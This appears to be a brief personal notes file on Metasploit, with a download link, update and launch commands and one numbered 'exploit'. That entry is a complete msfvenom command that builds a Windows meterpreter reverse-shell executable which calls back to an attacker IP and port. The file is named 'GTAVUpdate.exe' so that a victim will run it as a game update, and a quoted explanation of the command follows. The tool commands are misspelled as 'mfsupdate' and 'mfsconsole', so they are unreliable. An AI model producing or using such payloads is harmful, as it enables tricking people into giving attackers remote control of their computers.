### Link to Metasploit Download: https://github.com/rapid7/metasploit-framework/wiki/Downloads-by-Version 

### Metasploit commands: 

mfsupdate - This will up date it to the latest version

         If the above command doesn't work use "apt update" as root


mfsconsole - to open up metasploit

### Exploits
1. Creating reverse shell by victum downloading malicious .exe.

msfvenom -p windows/meterpreter/reverse_tcp -a x86 –platform windows -f exe LHOST=192.168.195.72 LPORT=4444 -o /root/Desktop/GTAVUpdate.exe

"The command above instructs msfvenom to generate a 32-bit Windows executable file that implements a reverse TCP connection for the payload. The format must be specified as being type .exe, and the local host (LHOST) and local port (LPORT) have to be defined. In our case, the LHOST is the IP address of our attacking Kali Linux machine that we got in the last command, and the LPORT is the port to listen on for a connection from the target once it has been compromised." ( Check reference with corresponding exploit number )


